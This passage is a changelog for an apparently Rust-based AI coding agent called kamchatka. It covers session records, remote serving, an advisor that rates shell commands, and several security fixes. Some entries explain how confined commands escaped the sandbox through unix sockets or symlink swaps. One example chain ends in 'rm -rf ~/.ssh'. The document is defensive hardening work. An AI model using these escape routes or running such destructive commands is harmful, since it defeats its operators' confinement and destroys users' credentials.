- **A `/restart` that cannot start a fresh session still says where the old one went.** The line
  naming the record was dropped when the wiring failed, and the error came out alone.

- **A resumed session's record carries on numbering from the saved one's**, with the runtime: its
  first record, `session.resumed`, is the one after the last record of the session it was resumed
  from, and a permission question is never numbered like one asked before the resume. The `log`
  tool's note on `since` is about the first number rather than `1`.

- **`/quit` and `/restart` wait for a running turn before the record is written.** Both ended the
  loop at once, and an interrupt does not abort a step already in flight, so the rest of a streamed
  answer and the result of a running tool landed after `session.finished`, in files already
  written, while a restarted session ran beside it. The screen and a served session now stop the
  turn and take in what it does until it ends, for up to five seconds (`app::LEAVING`); a turn
  still going then is said to be, and the record ends on its `turn.interrupted`. `/quit` stops the
  turn as `/restart` already did. `App::wait_for_turn` is the wait, for a loop of its own.

- **What a `fork` is charged counts against the spend ceiling.** A fork is a kernel of its own,
  and the ceiling was added up off this session's events alone, so a model calling `fork draft`
  over and over spent a full-context request each time and none of it reached `/spend`. The fork
  adds what its provider reported once its request is over, and the session counts it when the
  call finishes, stopping the turn there if that crosses the line.

- **`fs write` and `fs edit` no longer empty a file before writing it.** The open truncated, so a
  full disk or a killed process midway left a file shorter than either version of it. The new
  contents go into a file beside it, which is renamed over it, and the directory both happen in is
  opened beneath what it was allowed under, as `Reach::open` does. A rename puts a different file
  at the path, so the permission bits are copied across, and the file is written in place as before
  where a rename would change more than its contents: another hard link shares it, the new file
  would not have its owner and group, its owner made it read-only, the directory will not take a
  new file, or its name leaves no room for the temporary's suffix. Extended attributes are not
  carried. `Reach::replace` is the operation.

- **The file tools open what they checked.** `read`, `write`, `edit` and `grep` resolved a path,
  checked it against the reach and then opened it by name, so a directory replaced by a link
  between the two - by a background command the model had left running, say - was followed out.
  They open through `Reach::open` now, which on Linux is `openat2` with `RESOLVE_BENEATH` from the
  directory the path was allowed under, and the kernel refuses the swap. A kernel without
  `openat2`, and every other platform, opens as before. `grep` opens a file reached through a link
  by what the link resolved to, since an open that stays beneath the root refuses an absolute link
  even where it points inside.

- **A headless run that leaves on an error still records a session that ended.** The line driver
  ends the session itself and returned before it got there on a line it could not read or a stdout
  that went away, so the record was written with no `session.finished` - which reads as a process
  that was killed. The program ends the session wherever the log does not already say it ended.

- **The model cannot take off a pin the person made, on an item it once pinned itself.** What the
  model had pinned was a list of identifiers only its own moves wrote, so an item the person
  unpinned and pinned again stayed on it, and the model's next `restore` removed the person's pin.
  A pin is the model's now while the item still carries the note the model pinned it with; the
  person's pins carry none, and a note the model pins as it writes carries its reason.

- **`--compact` is refused unless it is a fraction.** `80`, meant as a percentage, installed no
  compactor and said nothing, and zero or less installed one that took every tool result. The
  settings file's `compact` is held to the same rule.

- **A session is not recorded into a directory somebody else can read.** The record goes under
  `$TMPDIR/kamchatka`, a fixed name in a directory every user shares, and a directory another user
  made there first could not be made private - the `chmod` failed and was ignored, so the
  transcript went in anyway, readable by them. And the snapshot's name was checked with `exists`,
  which answers no for a link to nothing, so a link planted at the predictable name was written
  through. The directory has to be one only its owner can enter now or nothing is recorded, and
  anything at all at the snapshot's name makes it taken.

- **The browser relay in `examples/` refuses requests from other pages.** It checked neither
  `Host` nor `Origin`, so any page open in the same browser could put `/events` in a frame to open
  a tab and post to `/do` - a line typed into the session, or a question answered `allow` - and a
  page on a name made to resolve to this machine could read the stream as well. A request now has
  to name an address or `localhost`, come from the relay's own page if it says where it came from,
  and post its command as JSON.

- **A blank line down a pipe is nothing, as enter on an empty prompt is.** A headless run sent it
  as an empty message and paid for the answer, and trimmed only the end of a line, so `  /help`
  was a command at the prompt and a message down a pipe.

- **`fs edit` counts overlapping occurrences.** `\n\n` is in three newlines twice, and counted as
  once the edit went ahead on the first and said it had replaced the only one.

- **`grep`'s `ignore_case` reads a quoted `"true"`**, and refuses a word that is neither, the way
  `files_only` beside it always has; it ran a case-sensitive search instead.

- **The compaction panel's header reads as a sentence.** It had fourteen spaces in the middle of
  one, from a string continued without its `\`.

- **A client attaching mid-turn no longer loses the records written while it attached.** The
  projection read the items and the questions waiting and only then the sequence it reflects, while
  the turn went on writing on a task of its own - so a record landing in between was in neither the
  projection nor the stream after it. When that record was `permission.requested`, a piped
  `--connect` saw no question, detached, and left it unanswered. The sequence is read first now; a
  record in that window arrives in both, and the protocol's docs say to apply records by identifier.

- **`--connect`'s minute of reconnecting is a minute per drop.** The time spent waiting was never
  reset after a connection was picked back up, so enough short outages over a day added up to the
  minute, and the next drop gave up without an attempt, saying the session had not answered for
  sixty seconds. It starts again once the session answers on a connection.

- **An `inspect` too large to send is answered in words.** Asking for an item's earlier version is
  how the protocol tells a client to get past an oversized record, and the answer went out as the
  same oversized frame, which the client refused by closing the connection. A command's answer is
  held to the record's rule now: a `failed` naming its size.

- **A socket that cannot be made private is not left behind.** Failing to set its permissions after
  the bind returned without removing the file, so the next `--serve` at that path was refused as a
  stale socket.

- **The model's `context revise` refuses what a person's edit refuses.** A picture, a turn recorded
  as blocks, and a turn that is a call and nothing else are refused by `App::revise`, because text
  written over them destroys what the text was never the whole of - and the model's way in skipped
  the question. Under `--gemini` a revised turn lost its calls, and their results were orphaned and
  quietly repaired out of the request after it.

- **`kamchatka --print-config > kamchatka.json` works.** The settings file was looked for and read
  before the flag was, and the shell had already emptied the file being redirected into - so the
  one documented use of the flag failed with a parse error and left an empty file behind.

- **A settings file's `system` is not pushed again into a resumed session.** The resumed context
  already holds the instruction its first run was given, pinned, and every `-r` added another copy
  beyond compaction's reach. A typed `-s` beside `-r` is still honoured.

- **Two panics on text somebody else wrote.** A tool's output streaming in wide characters was
  shortened by a count of characters taken from a length in bytes, which went below zero once the
  output passed the bound in bytes while short of half of it in characters - a panic inside the
  event handler every loop runs, and in a release build a marker prepended on every fragment
  after. And `context search` found its match in the lowercased line and sliced the line as
  written at the same offset, which lands inside a character wherever lowercasing changes one's
  length: a Kelvin sign before the match, and the turn was gone.

- **A `shell` call answers when its output is not text, and when it leaves something running.**
  Standard output was read a line at a time as UTF-8, and the first line that was not stopped the
  reading - so `cat` of a picture left the pipe full, the command blocked writing into it, and the
  call never came back; standard error was read the same way and lost whole to one Latin-1 byte.
  And the end of standard output was followed by a wait for the end of standard error with no
  clock on it, so `python3 -m http.server > log &` - the background job holding the pipe - was a
  call that never answered and an `esc` that did nothing. Both streams are read as bytes and shown
  lossily, the wait for the command is watched for the interrupt the way the reading is, and
  standard error gets a moment to drain once the command has gone: a result says so when something
  the command started is still holding it.

- **`fs write` no longer follows a dangling symlink out of the working directory.** A link to
  something that did not exist could not be canonicalized, so the boundary check took it for a
  file about to be created, resolved its parent, and approved the link's own path - and the write
  then created the link's *target*, wherever it pointed. A confined command may make links in the
  working directory, and a cloned repository may carry one. The check follows a link it cannot
  canonicalize now, the way the open will, and `Sandbox::reaches` gets the same answer since the
  two share the function.

- **`/step` with a message, refused, said it in a sentence with a hole in the middle.** The
  refusal was written as a two-line string literal without the `\` that joins them, so twenty-six
  spaces of source indentation sat between `send it on its own` and `and it waits`. `cargo fmt`
  does not rewrap the inside of a literal and the test asserted on the first half, so nothing had
  an opinion about it; the test reads the line off `App::loose` now, where it is not wrapped.

- **The published crate no longer carries a compiled Python file.**
  `contrib/__pycache__/laya_advisor.cpython-314.pyc` was committed by accident and `cargo package`
  takes what `git` tracks, so bytecode for one interpreter version went out inside 0.14.0.
  `.gitignore` covers `__pycache__/` now. The advisor script beside it is unaffected.

- **A confined command could have a process outside the confinement act for it.** Landlock governs
  a `connect` only from ABI 9, so every pathname unix socket under `/run` - the session bus, the
  compositor, a container daemon - answered a confined command, and each of those does what it is
  asked with none of the ruleset in force: `systemd-run --user` read and wrote a home directory
  that the same command, run directly, was refused. The working directory was the edge of the
  world for `open` and not for this.

  The ruleset handles `ResolveUnix` where the kernel has it, and grants it on every writable path
  the way it grants `Truncate`, so a command may connect to a socket it could have written to and
  to no other.

  What that costs on Linux 7.1 and up: a daemon reached over a socket outside the working
  directory now needs `--sandbox-allow <the socket>`, and `--sandbox-read` will not do it -
  connecting is the writing half of the rule, because what comes back from a socket is whatever
  the process behind it was willing to do.

- **A browser watching a session through `examples/phone.rs` came back after `/restart`.** It
  could not. `EventSource` reconnects with `Last-Event-ID`, which the relay hands the session as
  `attach { since }` under the name it read off the first projection - and behind that address is
  now a session of its own, with a log of its own, so the attach is refused. That refusal went
  through to the page as an error, the stream closed, the browser opened another a second later
  carrying the same watermark, and the same line arrived again for as long as the tab was open.
  The one thing nobody could see was the session the restart had just started, whose first line
  says where the old one was written.

  The relay does what `remote::Client` does with the same answer, because a relay is a client:
  only a fresh attach can succeed now, so it puts down the watermark and the name and makes one.
  The `attached` that comes back carries the new session's `seq`, which is the `id:` that puts the
  browser's own watermark where it belongs. A version refusal is still passed on untouched -
  nothing mends that one. `examples/gateway.rs` shares the relay and is fixed with it, for the
  restart at the other end of it.

- **`session.finished` was recorded twice for a session `/restart` replaced.** A served loop and a
  headless one each end their own session, because the last record is owed to the stream they are
  writing, and `wiring::Setup::relaunch` ended the one it was handed as well - so the log said
  nothing more would be recorded and then recorded it again. It now ends a session only where the
  loop that handed it over has not, asked of the log, which is the thing the record it is about to
  write is made of. A loop that leaves the ending to `relaunch`, as the drawn one with no socket
  does, is unchanged.

- **A `call` written as a string of JSON is still a call.** `xiaomi/mimo-v2.6-flash` sends the
  wrapper's contents as text, `{"call": "{\"action\": \"read\", …}"}`, and it was not read through
  at all: `action` was not found, so the call declared every operation its tool has and a session
  granted `fs:read` could not read a file, with ``the `action` argument is required`` as the only
  explanation. One that parses to an object is taken, the way flat arguments already were; one that
  does not is refused saying what arrived.

- **A call whose arguments never parsed says what is wrong with them and shows that part.** It
  said `the arguments were not JSON` and quoted the first 200 characters, which is the wrong two
  hundred wherever the fault lies past the cut: the message quoted the part that was fine and left
  out the part that was not. It now carries the parser's own account - where the text stops, or
  where an escape went wrong - and a window around that rather than the opening.

## [0.14.0] - 2026-09-21

### breaking

- **The `assisted-shell` feature is `shell-advisor`.** The last of the "assist" spelling, which
  is a word about the other kind of model. One mechanism with two names is a bug by this
  repository's own rules, and the advisor is what this one is called everywhere else.

  Nothing about what it does moved: `--advise` in a build carrying it still asks for the verdict
  and the rating both.

- **The advisor's three variables are `KAMCHATKA_SYSTEM1_*`**, where they were
  `KAMCHATKA_TYPESAFE_*`: `KAMCHATKA_SYSTEM1_API_KEY`, `KAMCHATKA_SYSTEM1_BASE_URL` and
  `KAMCHATKA_SYSTEM1_MODEL`. A session exporting the old names loses its advisor with the message
  that asks for a key, rather than failing quietly.

  `TYPESAFE_API_KEY`, without the prefix, is unchanged and still read - it is TypeSafe's own
  documented variable and not this program's to rename. The three that moved are the ones this
  program invented, and they name the kind of model rather than the company selling one: the
  question types a System One engine answers are the category's, the open ones arriving now have
  the same three, and `KAMCHATKA_SYSTEM1_BASE_URL` has always been able to point somewhere else.

  `endpoint::advise::Account` follows, with `TypeSafe` and `OpenRouter` becoming `Dedicated` and
  `Borrowed` - which is what the two cases were about all along. One is a key held for the
  decision service, wherever that is pointed; the other is the conversation's own key, and it is
  the only one carrying a rule about where it may go. That rule is unchanged, and so is the test
  that holds it.

- `tools::Rated` has a `worst` field and is `#[non_exhaustive]`, which it should have been from
  the start - it is a struct this crate answers with and nothing outside it builds. Reading it is
  unchanged; building one by hand is what stops compiling, and `protocol::Judged` grew the same
  field under the same rule.

- `protocol::Message` has an `Oversized` variant, and `protocol::write` is split into `framed` and
  `write_frame` - which is what lets a caller ask how long a message is before sending it. Adding
  the variant is not a break on the wire, because `Message::Unknown` is what an older client reads
  it as and reads as nothing; it is a break for anything in Rust matching on the enum, which is not
  `#[non_exhaustive]`.

- `endpoint::connect` and `endpoint::gemini::connect` take `Option<&str>` rather than anything that
  becomes a `String`, because a session may now have no model. `None` builds the client and skips
  the probe, since there is nothing to ask a context limit about; an embedder that always names one
  wraps the argument in `Some`.

- `wiring::Setup` has a `record` field, `true` by default, which is what `--no-record` turns off.
  A `Setup` built with `..Default::default()`, the shape its own docs give, is unchanged; one
  written out field by field names it now.

### added

- **`wiring::record` and `Setup::relaunch`: the safety net is the library's.** Every run of the
  program writes its session out when it ends, and `/restart` writes the old one out on the way to
  the new one. Both were private to `main.rs`, so an embedder driving an `App` with a loop of its
  own had neither, `examples/phone.rs` included. `record` writes the log and the snapshot under
  the temporary directory, `0700`, beside rather than over a session of the same name, and says
  where; `Setup::relaunch` ends the session it is handed, records it unless `Setup::record` is
  off, and wires a fresh one out of the same settings under a fresh name. `main.rs` calls both
  where it used to have its own.

- **`/restart` writes the session out and puts a fresh one in its place**, which is what quitting
  and running the program again would do, without quitting. The old session's record is the same
  one the end of a run writes - a session somebody restarted is a session that ended, and a run
  abandoned halfway is the case that safety net is most for - and the line naming it is the first
  thing the new session says, because the new one is the only place left to say it in.

  It goes back to the **flags**, not to where the session had got to: the model is `--model`
  again, the permissions are `--allow` and `--deny`, a tool `/tools toggle` switched off is back,
  `--system` and `--files` are re-read, and the context is empty. What carries over is what cannot
  be rebuilt cheaply or at all - the provider connection, the MCP servers, whose tools are
  installed into the new session rather than their processes respawned, and the sandbox, which is
  a ruleset that cannot be lifted once applied. A session started with `-r` restarts into an empty
  one: the snapshot is where the run began, and the command is somebody saying they are done
  with it.

  A running turn is stopped rather than the command refusing until it ends, because a model that
  has found a loop is the commonest reason to type it.

  It works in all three loops. A piped run keeps reading the same input, so the lines after it run
  in the new session - one reader for the run rather than one per session, or whatever the old one
  had read ahead goes with it. Clients attached over a socket are disconnected, since a watermark
  is a record number in a log that is gone; `examples/browser.html` retries and comes back into
  the new session by itself.

- **`SYSTEM1_ADVISOR_COMMAND`: an advisor running on this machine, and nothing leaves it.** Set
  it to a command line and it is used instead of the three `KAMCHATKA_SYSTEM1_*` variables,
  which are then not read at all. `kamchatka/contrib/laya_advisor.py` is the one to point it at:

  ```console
  $ pip install laya
  $ export SYSTEM1_ADVISOR_COMMAND="$HOME/ai/venv/bin/python kamchatka/contrib/laya_advisor.py"
  $ kamchatka --advise
  ```

  This is the honest fix for the disclosure `--advise` is careful about. Everything
  `tools::advice` says is about a third party reading a tool's arguments - which for a write is
  the text being written and for a shell call is the command line - and pointed at a local
  engine there is no third party. The flags still say what they say, because what a flag turns
  on must not depend on an environment variable, but the thing it guards against is not
  happening.

  It is a *command* and not a path because [`laya`](https://github.com/NandhaKishorM/laya) ships
  no executable: no HTTP server, no CLI, no `python -m laya`. It is a library, so the smallest
  thing that reaches it from another process is an interpreter and a script, and the shim is
  that script - about forty lines, most of them comments, because laya's question dicts and
  answers already use the same three types under the same names as the hosted engine. The
  protocol is therefore not a new one: it is the body `Jev::render` builds, one JSON object per
  line, read back by the same `Answers` the HTTP path uses.

  Both of the child's streams are held rather than inherited, which matters most on a first run:
  `laya` downloads a checkpoint and says so at length, and a child sharing the terminal writes
  over the screen `ratatui` is drawing. Piping it is not enough on its own - a pipe nobody reads
  fills and blocks the writer, so the engine would stop answering while writing its own
  diagnostics - so stderr is drained for the life of the child and the last twenty lines are
  kept, hung on the end of whatever failure they explain.

  The process is started once and kept. A 421M-parameter checkpoint costs seconds to load and
  milliseconds to run, so loading one per question would put that wait in front of somebody
  deciding whether to press `y` - which is the one thing this kind of model was chosen for not
  doing. It is killed with the session, and its stderr is inherited rather than piped, so what
  it says about itself reaches the terminal instead of filling a buffer nobody reads.

  Every failure closes the pipe: a command that is not there, a child that stopped answering, a
  line that did not parse, a question that took longer than 30s. Not because one lost question
  matters, but because the *next* read off a doubtful stream is the answer to the question
  before it - an advisor confidently rating the wrong command is worse than no advisor. After
  that the standing rules decide alone, which is what an unreachable hosted advisor already did.


- **The released binary is built with `shell-advisor`.** It is the one feature that has to be
  compiled in to exist at all, and somebody who downloaded a binary cannot add it afterwards - so
  the download was a `--advise` that the readme documents and the artifact did not have.

  Nothing is sent anywhere without `--advise` on the command line, which is the disclosure and
  always was. What the feature gate buys is keeping a third-party dependency out of builds that
  do not want one, and a released binary is by definition not one of those. What it costs is that
  the two opt-ins become one for anybody using this binary: in a build carrying both, `--advise`
  turns on the verdict *and* the rating, and the rating is asked about every command the model
  writes rather than only the ones the rules would allow. The flag's own `--help` names that
  wider disclosure; building from source with `--features advise` alone is still the narrower
  one.

- **A command joined at its `|`, `&&` or `;` is rated stage by stage and drawn as its worst
  stage, with that stage underlined.** One score for a whole command line is the reading a long
  chain is worst served by: three quarters of `cargo build --release && cargo test && rm -rf
  ~/.ssh` is the work an agent does all day, and it is the last quarter a person answering has to
  see. Every stage is a question in the *same* request, evaluated on its own against the same
  state, so a twelve-stage pipeline costs the round trip a one-stage command costs and no stage's
  answer can be moved by another's.

  The fold is over what each stage is **shown** as and not over what it scored, and the order is
  the whole of it. A stage scored `0.4` at 95% is a confident `reads`; one scored `0.1` at 30% is
  a reading nobody could make, and `Rated::shown` lifts it off green because green is the colour
  that says a command is safe. Fold the scores and `0.4` wins, and the command is drawn green on
  the strength of the other stage's coin toss. That is the property
  `an_unsure_rating_is_never_drawn_safer_than_it_scored` holds one stage to, and it does not
  survive being composed unless the fold is done in this order.

  The whole command is folded in with the stages rather than replaced by them, which is what
  makes this only ever a tightening: a pipeline whose every link is ordinary and whose
  composition is not still earns its band from the reading that can see the whole thing, and a
  stage whose answer never arrived costs a tightening that might have happened rather than
  producing one that should not have.

  What is drawn is an underline under the stage that earned the band, in the command the panel is
  already showing. Not a colour - the highlighting still says which part of the stage is a path -
  and not a second line naming the stage, which would cost a row at a terminal and most of the
  screen on a phone. The band line above it is unchanged. `protocol::Judged` carries the byte
  range so a client can point at it too, because that is the one thing the other end cannot work
  out for itself: it would need `joints`, which is Rust in this crate, and which stage the
  advisor liked least, which nothing but the advisor knows.

  A command is rated whole, exactly as before, when it has no joints in it, when it is a heredoc
  (`joints` declines anything with a newline, so a long Python script costs nothing here), when
  it is longer than the 2 kB an argument is cut to - a stage from past the cut would be placed
  against a command the advisor was not shown the end of - and when it has more than eight
  stages, where placing the first eight and folding those would be a rating that silently covered
  part of a command.

- **A turn can be stopped by typing `/stop`, which is the only way a browser can stop one.**
  `esc` and `ctrl+c` are keys and a page has neither, so a session driven from a phone had no way
  to interrupt a running turn at all - `protocol::Command::Interrupt` has been on the wire since
  the first version of it and is a button nothing was obliged to draw. `/step` has pointed at
  this name in as many words for longer than it has existed.

  A turn resting on a permission question is a case it deliberately does not claim. That turn is
  not running - resting is what lets anybody answer it - and an interrupt reaches nothing, so the
  question would still be there afterwards. What ends that turn is denying it, and `/stop` says
  so rather than reporting that nothing is running.

- **A context item can be edited in a browser, where `e` edits one at a terminal.** A row's body
  opens as a box holding what the item says; typing in it and letting go puts that back through
  the same `App::revise` the keys commit through, so the item keeps its identifier, its kind, its
  state and its place in the conversation, and what it said before becomes a version page. The
  row is still what expands and collapses it - a tap on the text is somebody reaching for the
  keyboard, not somebody closing the row.

  An item that has been rewritten carries a second control, left of the state one, saying which
  of its versions the box is showing - `v3/3` for what it says now. Tapping cycles back through
  what it used to say, which is the same history the terminal reads with `enter` and the same
  numbering: `v1` is the oldest still kept. An older version is read-only, because putting one
  back is a *restore* and somebody looking at what a message used to say has not asked for it to
  say that again.

  The three shapes no edit can reach - a picture, a turn recorded in blocks, and a turn that is
  nothing but a call - say so on the row rather than only when an edit is refused, which is
  `protocol::Listed::beyond`. A box let go of unchanged writes nothing at all: no record, no
  version page, and no checkpoint, because an operation that changes nothing takes none.

- **A settings file is found where you are standing, and `--print-config` hands you one to start
  from.** `kamchatka.json` ships in the crate and in the release archive, and `cargo install`
  copies no files - so the starting point reached everybody except the people who installed this
  the way the readme tells them to. The binary carries a copy now, and
  `kamchatka --print-config > kamchatka.json` is the same bytes wherever it came from.

  Given no `--config-file`, two places are looked in: `./kamchatka.json`, then
  `kamchatka/kamchatka.json` under `XDG_CONFIG_HOME` or `~/.config`. The working directory first,
  because a file next to the thing it describes is the one somebody means, and nothing walks up
  from there - the surprise grows with the distance, and typing the flag costs one flag. A file
  that applies because of where you are standing is one that can surprise you, so a session that
  picked one up says `settings read from <path>` into the conversation, which is what every
  projection carries. A path somebody typed is not announced, because they know which file it was.

  Nothing is looked for under `--connect`, which takes nothing else on principle: the model, the
  key, the tools and the sandbox all belong to whoever is serving.

- **`--serve` and `--connect`: a session with a socket in front of it.** The third loop over the
  same `App`, beside the one that draws and the one that reads lines. `kamchatka --serve
  unix:/run/k.sock` runs a session nobody is looking at; `kamchatka --connect unix:/run/k.sock`
  attaches to it, drives it from lines on stdin, and writes what `--headless` writes - the records
  to stdout, what a person reads to stderr - so it is a drop-in for `--headless` in a script.
  Nothing in `nachalnik` knows any of this exists, which was the test this was held to rather than
  a remark about it.

  **The session belongs to the program running it, not to whoever is attached**, and every other
  decision falls out of that one. A turn carries on with nobody watching, a question waits for
  somebody to come back and answer it, and a client picking the session up an hour later picks up
  the same session. `--connect` detaches when its input closes and never ends anybody's session on
  the way out.

  **Two streams, and only one of them can be lost.** A `Record` is numbered from 1, is in the
  session log, and the log is unbounded by decision - so the numbered half of what a client reads
  is not something the server hands out, queues, or is able to drop: each connection holds a
  `Kernel` of its own and reads `history_since(wherever it had got to)`. A client that fell behind,
  lagged, slept, or was not connected when a record was written gets it by asking for it by
  sequence. The other half is `model.delta` and `tool.output`, which are not in the log unless
  `Config::record_progress` says so - unnumbered, best-effort, and gone once they have gone past,
  with a count of what was missed. What that buys is that **there is no outbound queue per client
  anywhere in the server**: a connection that stops reading stops being written to, and loses
  exactly the thing that could not have been recovered anyway.

  **An event stream on its own cannot render a conversation, and pretending otherwise is the
  mistake this avoids.** The log names things rather than copying them - `context.added` carries an
  identifier, a kind, a label and a token count, and not one word of content - which is what keeps
  it affordable enough to keep for ever, and what leaves a client fed nothing but records able to
  follow a turn as it streams and unable to render anything that happened before it connected. So
  attaching answers with a *projection*: the conversation as it reads now, every item as a row, the
  budget, the questions outstanding, what the policy will say. Deliberately not a `Snapshot`, which
  carries every item's whole content and would push megabytes at a phone that has asked for
  nothing; the whole of any one item is an `inspect` away.

  **There is no authentication in the protocol and none is planned**, so where it listens is the
  whole of the boundary: a unix socket's file permissions, or a loopback port. Binding anywhere
  else is refused rather than documented as something not to do, because this protocol carries a
  `shell` tool - reaching the session is reaching the machine. Across a network, tunnel something
  that does authenticate.

  Newline-delimited JSON rather than a length prefix: `serde_json` escapes every control character
  it writes, so a compact value never contains a literal newline and there is nothing for a
  delimiter to be confused by - and the stream stays readable with `nc` and `jq`, which a frame
  header would have cost for nothing. What remote control added to this crate's dependencies is
  `tokio`'s `net` feature and `socket2`, which is one method on a port and a crate `tokio` already
  builds for `net` - which is why `remote` is not behind a feature of its own the way `tui` and
  `mcp` are.

- **`examples/attached.rs`: a client of somebody else's session over a port, in about a hundred
  lines.** It attaches, prints the projection, asks a question, follows the turn, refuses any
  permission question it is asked, reads the item the answer was recorded as, and detaches. What it
  reaches for is `remote::protocol`, `tokio`, and three plain data types the protocol borrows from
  `app` - `Speaker`, `Did` and `Page`, an enum of seven, an enum of three and two strings. No `App`,
  no wiring, and not `remote::Client`, which is how the claim that `protocol` is what moves if
  somebody else needs to speak this gets checked rather than asserted. Its header carries the wire
  transcript, because a client in another language needs the JSON and no Rust at all.

- **A served session draws too, so one session is the desk and the phone at once.** `--serve` used
  to mean *instead of* a screen: the third loop took the `App` and there was nothing left to draw
  with. It is now the drawn loop with a socket beside it wherever there is a terminal to draw on,
  which is the shape the fan-out was already built for - a connection is a task holding a `Kernel`
  and an mpsc sender, and only the four things that need `&mut App` come back to whichever loop has
  it. `remote::Serving` is that half of `Server::run` extracted: `pump` says what the session has
  said, `arrived` and `attend` take on a connection, `asked` and `answer` do what it asks. Two
  branches in the loop that has the keys, and no change to the protocol.

  Three calls rather than one loop because a `select!` branch may borrow the receiver or the `App`
  and not both, which is what `Asked` and `Arrived` are: the value that passes between waiting and
  doing.

  **`App::keys` is now a fact about whoever just asked**, not about the session. It says whether
  `/help` lists the key bindings, and one `App` has two audiences the moment it is drawn and served
  together - so a client's command sets it around the one call that reads it. A `/help` at the desk
  has the keys and the same `/help` from a browser does not, which is what the flag was for before
  a session could be both.

- **`examples/phone.rs`: a session in a browser, from one command.** `gateway.rs` relays to a
  session somebody else started, which is the honest shape for a relay and two commands for a
  person. `cargo run --example phone` wires a session of its own, binds it to a loopback port the
  kernel picks, and serves the same page in front of it. The HTTP half moved to `examples/relay/`
  and is included by both with `mod relay;` - the way `tests/common` is - so `gateway.rs` is still
  only a relay and neither example restates the other.

- **`examples/gateway.rs` and `examples/browser.html`: a session in a browser, from a phone.** A
  browser cannot open a TCP connection - not inconveniently, at all - so something has to terminate
  HTTP in front of a session. The gateway is that, in three routes, with no framework, no router
  and no dependency this crate did not already have; the page is one file with no build step. The
  semantic protocol is not touched, which is what a gateway is for.

  **`text/event-stream` already had the protocol's shape in it**, and that is why it is SSE rather
  than a WebSocket. An event may carry an `id:`, and a browser that loses the stream reconnects by
  itself and sends `Last-Event-ID:` - which is exactly `attach { since }`. So the browser implements
  resume with no client code at all, which is the fiddliest part of a client and eighty lines of
  `remote::Client`. The negative space matches too: an event with no `id:` does not move
  `Last-Event-ID`, so records and the projection get one and fragments of a model still typing do
  not - a browser never tries to resume from something that was never recoverable. Measured against
  a live session: reconnecting with `Last-Event-ID: 12` was answered with records 13 onwards and no
  second copy of the projection.

  A WebSocket would be one connection instead of two and would cost a handshake, client-frame
  unmasking and fragmentation - or a dependency - and every line of that reconnection. Commands go
  the other way by `POST`, and there are four or five of them in a session.

  **There is no authentication in the gateway and no encryption.** `kamchatka --serve` still refuses
  to listen anywhere but loopback; the gateway takes its listen address outright and says what a
  non-loopback one means, because an example somebody runs on their own network for an afternoon is
  a different thing from a program's default. Whatever reaches it reaches the `shell` tool.

- **`App::decide`, `App::notes` and `App::queued`.** The first is the whole of what answering a
  permission question is, in one place: `App::answer`, which is the half that was already shared,
  plus honouring `always` over what the policy really consulted rather than over what the tool
  declared, sweeping the questions already queued behind this one, and driving the turn on once
  none are left. Those three lived beside the keys, so the keys did them and the headless driver
  did not - and a third loop reaching the same fork is what made it a function rather than a
  fourth copy. `App::notes` is the program's own lines since a watermark, with the rule about
  counting the *filtered* sequence stated once instead of in each loop that prints them.
  `App::queued` is the message waiting for a running turn to end, exposed because there is room
  for exactly one and a second client needs to be told when its line replaced somebody else's.

- **Two socket options and a reconnection policy, for a port rather than a socket file.**
  `TCP_NODELAY`, because Nagle holds a small write until the last one is acknowledged and every
  frame here is small; and keepalive, because a peer whose machine slept sends no `FIN` and a read
  waits for ever - on the session that is a connection task holding a `Kernel` and never reporting
  the client as gone. Neither matters on loopback, which is why neither was there. `socket2` is a
  direct dependency for them and is not a new crate in any sense that costs anything: `tokio` builds
  it for `net` and `reqwest` for its own reasons.

  The reconnection was five attempts a quarter of a second apart, which is right for a socket file -
  the only way to lose one is the host going away, and it either comes back at once or it is not
  coming back - and useless over a port, where the ordinary reason to lose a connection is a laptop
  changing access points and the ordinary time to get one back is several seconds. Giving up after
  one and a quarter was a client reporting a session lost while it was still there. It backs off
  from a quarter of a second towards five, for up to a minute, and says how long it waited when it
  gives up.

  None of the three is observable through the protocol, so the one test about them is about the
  *platform*: both are set on a real loopback pair, `TCP_NODELAY` is read back off it, and the
  keepalive is made a second time and its answer asserted. It cannot be read back, because `tuned`
  drops the result on purpose - a machine that refuses one of these should cost somebody a
  connection option and not a session - so making the call is the only way to find out whether the
  machine takes it. `socket2` gates `with_interval` by operating system, and CI builds on three of
  them.

- **`/cleanup`, which is `ctrl+l` as a command.** It takes the program's own lines off the chat -
  what it said about what it did, and what it answered a command with - and leaves the
  conversation, which is the context and is not this program's to take away. `clear_notices` was
  reachable only by a key, so the two loops with no keyboard could not reach it at all, and the one
  where a pile of notices is the whole screen rather than a quarter of a tall one is the browser.
  It says nothing when it is done, which is that function's own rule: a line reporting that the
  lines are gone would be the first line of the pile it just cleared.

  **It is not called `/clear`**, and the name is the one decision in it. Everywhere else that word
  is typed at an agent it means the conversation, and this deliberately leaves the conversation
  alone - so the one thing somebody would be typing it for is the one thing it does not do. It is
  the trap `/load` declines to set by not calling itself `/resume`. `/clear` is answered rather
  than left to the line that says there is no such command, because the two things it could have
  meant are two different commands here and somebody told only that it does not exist would find
  neither: it names `/cleanup` and `/exclude all`, and says that the second is a state change and
  comes back.

  **It breaks an invariant two loops were relying on, which is most of what this cost.**
  `App::notes` is a watermark over the Note-and-Error lines and its own note says why that is safe:
  the filtered sequence is append-only, whatever the list underneath does. A clear empties that
  sequence, so a loop holding a mark of three against a sequence of nothing swallows the next three
  lines - silently, and for the rest of the session. `App::cleared` is a generation counter for
  exactly this, both loops read it, and `Message::Cleared` carries it to every attached client,
  which is also what makes a session two people are watching clear for both of them rather than
  one. Measured: breaking either reset fails only the test written for it.

- **`project`, and `Message::Projected` answering it: the projection again, and nothing else
  changes with it.** `attach` answers with one too and is the wrong way to ask, because a client
  takes an `attached` as *start again*: it has just been handed the conversation and the stream
  that carries on from it, so whatever it had drawn belongs to a stream it is no longer on. What
  the new command is for is the half of a session that is not the conversation: the items, the
  budget, what the policy will answer. Those cannot be added up from the stream, and the reason is worth stating
  because it looks as though they could - `context.added` names an item and says nothing about what
  the *next request* will do with it, and `going`, `left_out` and `marker` are answers to that
  question. They are worked out by projecting, so they are only true as of a moment.

  It is a separate variant from `attached` rather than the same one twice because a client takes an
  `attached` as *start again*. One that could not tell them apart would wipe its own screen to
  refresh a token count.

  `Attached::undecided` goes with it, and is the permissions tab's own figure: how many subjects the
  policy holds an opinion about and will simply ask. The rows deliberately list only what somebody
  has decided, so a client cannot count what is missing, and one showing two decisions while
  standing for eighteen answers is a different kind of dishonest.

- **The page has the terminal's four tabs.** One button in the top right corner cycles chat,
  context, permissions and events. The context view is the context tab's rows, with a button on
